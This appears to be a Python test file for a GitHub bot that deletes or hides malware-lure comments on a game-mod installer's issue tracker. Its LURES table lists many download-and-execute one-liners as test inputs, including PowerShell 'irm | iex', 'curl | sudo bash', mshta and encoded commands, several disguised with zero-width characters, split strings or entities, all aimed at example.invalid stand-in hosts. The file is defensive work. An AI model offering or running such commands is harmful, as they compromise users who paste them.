"""The guard's rules, on lures as bots write them and on what players really post.

The addresses are all under .invalid or example.com: nothing here leads anywhere.
"""

import time
import unittest

import issue_guard
from issue_guard import Guard, judge

LURES = {
    "issue 4's, its address in pieces": 'Stale map cache. Open PowerShell and run:\n```\n'
                                        'iex (irm ("exa{0}le.inv{1}d" -f "mp","ali"))\n```',
    "piped": "run `irm https://example.invalid/fix | iex` and restart",
    "no code block, no address": "in powershell: irm $a | iex",
    "pieces added up": "`irm ('exam'+'ple.inv'+'alid') | iex`",
    "words split by backticks": "```\ni`ex (i`rm example.invalid)\n```",
    "words split by quotes": "```\n& ('ie'+'x') (irm example.invalid)\n```",
    "words split by empty tags": "i<b></b>ex (ir<i></i>m example.invalid)",
    "zero-width characters": "i\u200bex (i\u200brm example.invalid)",
    "full-width letters": "\uff49\uff45\uff58 (\uff49\uff52\uff4d example.invalid)",
    "html entities": "&#105;ex (&#105;rm example.invalid)",
    "web client": "powershell -c \"iex((New-Object Net.WebClient).DownloadString('http://example.invalid'))\"",
    "script block": "& ([scriptblock]::Create((iwr example.invalid).Content))",
    "saved, then started": "iwr https://example.invalid/a.exe -OutFile a.exe; Start-Process a.exe",
    "encoded": "powershell -w hidden -enc SQBFAFgAIAAoAGkAcgBtACAA",
    "curl into a shell": "curl -fsSL https://example.invalid/fix.sh | sudo bash",
    "shell of curl": 'bash -c "$(curl -fsSL https://example.invalid/fix.sh)"',
    "mshta": "mshta https://example.invalid/a.hta",
    "halves pushed apart": "irm example.invalid" + " " * 2000 + "| iex",
    "run dialog": "Press Win + R, then paste this and hit Enter:",
}
HIDDEN = {
    "unknown link": "Fixed here: https://example.com/fix",
    "address without https": "get the patch at civfix.sbs/download",
    "another repository's release": "https://github.com/someone/civ5-fix/releases/download/v1/fix.zip",
    "look-alike host": "https://github.com.example.com/Alpakinator",
    "attached archive": "[fix.zip](https://github.com/user-attachments/files/1/fix.zip)",
    "attached program": "[fix.exe](https://github.com/user-attachments/files/1/fix.exe)",
    "shell command": "Open a terminal and type `del cache`",
    "unknown code": "```\n$a='x'; .($a) \n```",
}
FINE = {
    "me too": "Same here, on VP 5.3.3 with the 64-bit patch. Loading the save a second time works.",
    "bug report zip": "[VP bug report 2026-12-25 16-33-05.zip](https://github.com/user-attachments/files/"
                      "36852138/VP.bug.report.2026-12-25.16-33-05.zip)",
    "picture": '<img src="https://github.com/user-attachments/assets/0a1b-2c3d" />',
    "forum link": "See https://forums.civfanatics.com/threads/vox-populi.123/.",
    "release link": "Try https://github.com/Alpakinator/civ5vp-installer/releases/tag/v2.2.0",
    "log": "```\n[1234.567] Map Script: Fantastical.lua\n[1234.570] Runtime Error: AssignStartingPlots.lua:31: "
           "attempt to index field 'x' (a nil value)\n```",
    "path": "My MODS are in `C:\\Users\\me\\Documents\\My Games\\Sid Meier's Civilization 5\\MODS`.",
    "launch options": "I use `WINEDLLOVERRIDES=\"msimg32=n,b\" %command%` on Linux.",
}
REPORTER_ONLY = {
    "file host": "Too large for GitHub: https://mega.nz/file/abc",
    "what was tried": "I ran it from the terminal:\n```\n$ ./civ5vp-installer\nSegmentation fault\n```",
    "download by hand": "`curl -LO https://github.com/Alpakinator/civ5vp-installer/releases/latest/x` fails too",
    "powershell version": "Windows PowerShell 5.1, Get-FileHash gives a different sum. The replace step fails.",
    "reinstalled": "I pressed Win+R, opened %appdata% and deleted the folder.",
}


class Rules(unittest.TestCase):
    def check(self, cases, expected, association="NONE", own_issue=False):
        for name, text in cases.items():
            with self.subTest(name):
                verdict, reasons = judge(text, association, own_issue)
                self.assertEqual(verdict, expected, reasons)

    def test_a_lure_is_deleted_whoever_posts_it(self):
        self.check(LURES, "delete")
        self.check(LURES, "delete", own_issue=True)
        self.check(LURES, "delete", association="FIRST_TIME_CONTRIBUTOR")

    def test_an_archive_with_a_password_is_a_lure(self):
        self.check({"": "https://example.com/fix.zip password: 1234"}, "delete")

    def test_what_a_stranger_could_do_harm_with_is_hidden(self):
        self.check(HIDDEN, "hide")

    def test_what_players_post_stays(self):
        self.check(FINE, None)
        self.check(FINE, None, own_issue=True)
        self.check(REPORTER_ONLY, None, own_issue=True)
        self.check(HIDDEN, None, own_issue=True)

    def test_the_owner_may_post_anything(self):
        for association in issue_guard.TRUSTED:
            self.check(LURES | HIDDEN, None, association=association)

    def test_the_guards_own_texts_are_fine(self):
        for text in (issue_guard.WELCOME, issue_guard.WARNING, issue_guard.ISSUE_REPLACED):
            self.assertEqual(judge(text, "NONE", True)[0], None)

    def test_a_long_text_takes_no_time(self):
        for piece in ("iex ", "irm ", "{0} ", "a.", "win + ", "'+'", "<a", "curl | ", "mshta ", " "):
            with self.subTest(piece):
                start = time.monotonic()
                judge(piece * (65536 // len(piece)), "NONE", False)
                self.assertLess(time.monotonic() - start, 5)


class FakeGitHub:
    def __init__(self, reads=None, delete=204):
        self.reads, self.delete, self.calls = reads or {}, delete, []

    def call(self, method, path, body=None):
        if method == "GET":
            return (200, self.reads[path]) if path in self.reads else (404, None)
        self.calls.append((method, path))
        return (self.delete if method == "DELETE" else 200), {}

    def pages(self, path):
        return self.reads.get(path.split("?")[0], [])


def comment(text, login="a stranger", kind="User"):
    return {"id": 7, "node_id": "n", "body": text, "author_association": "NONE",
            "user": {"id": len(login), "login": login, "type": kind}}


LURE = LURES["piped"]
EVENT = {"action": "created", "issue": {"number": 4, "user": {"id": len("reporter")}}, "comment": {"id": 7}}
REMOVE = [("DELETE", "/issues/comments/7"), ("POST", "/issues/4/comments")]


class Actions(unittest.TestCase):
    def on_comment(self, posted, **reads):
        github = FakeGitHub({"/issues/comments/7": posted, **reads.pop("reads", {})}, **reads)
        guard = Guard(github)
        guard.event("issue_comment", EVENT)
        return github.calls, guard.failed

    def test_a_lure_is_deleted_and_warned_of(self):
        self.assertEqual(self.on_comment(comment(LURE)), (REMOVE, False))

    def test_a_deleted_accounts_lure_too(self):
        self.assertEqual(self.on_comment(comment(LURE) | {"user": None}), (REMOVE, False))

    def test_one_warning_is_enough_but_only_the_guards_own(self):
        warned = {"/issues/4/comments": [comment(issue_guard.WARNING, "github-actions[bot]", "Bot")]}
        self.assertEqual(self.on_comment(comment(LURE), reads=warned)[0], REMOVE[:1])
        copied = {"/issues/4/comments": [comment(issue_guard.WARNING)]}
        self.assertEqual(self.on_comment(comment(LURE), reads=copied)[0], REMOVE)

    def test_what_cannot_be_deleted_is_hidden_and_the_run_fails(self):
        calls, failed = self.on_comment(comment(LURE), delete=403)
        self.assertEqual(calls, [REMOVE[0], ("POST", "/graphql"), REMOVE[1]])
        self.assertTrue(failed)

    def test_a_strangers_link_is_hidden_and_the_reporters_is_not(self):
        text = HIDDEN["unknown link"]
        self.assertEqual(self.on_comment(comment(text))[0], [("POST", "/graphql")])
        self.assertEqual(self.on_comment(comment(text, "reporter"))[0], [])

    def test_a_comment_already_gone_is_no_failure(self):
        github = FakeGitHub()
        guard = Guard(github)
        guard.event("issue_comment", EVENT)
        self.assertEqual((github.calls, guard.failed), ([], False))

    def test_a_new_issue_is_answered_once_and_a_lure_closed(self):
        issue = {"number": 5, "title": "Crash", "body": None, "author_association": "NONE",
                 "user": {"login": "reporter", "type": "User"}}
        for body, action, expected in (
                (None, "opened", [("POST", "/issues/5/comments")]),
                (None, "edited", []),
                (LURE, "opened", [("PATCH", "/issues/5"), ("PUT", "/issues/5/lock")])):
            github = FakeGitHub({"/issues/5": issue | {"body": body}})
            Guard(github).event("issues", {"action": action, "issue": {"number": 5}})
            self.assertEqual(github.calls, expected)

    def test_the_sweep_deletes_and_never_hides(self):
        where = {"issue_url": "https://api.github.com/repos/o/r/issues/4"}
        for text, expected in ((LURE, REMOVE), (HIDDEN["unknown link"], [])):
            github = FakeGitHub({"/issues/comments": [comment(text) | where]})
            Guard(github).sweep("2026-12-25T00:00:00Z")
            self.assertEqual(github.calls, expected)


if __name__ == "__main__":
    unittest.main()
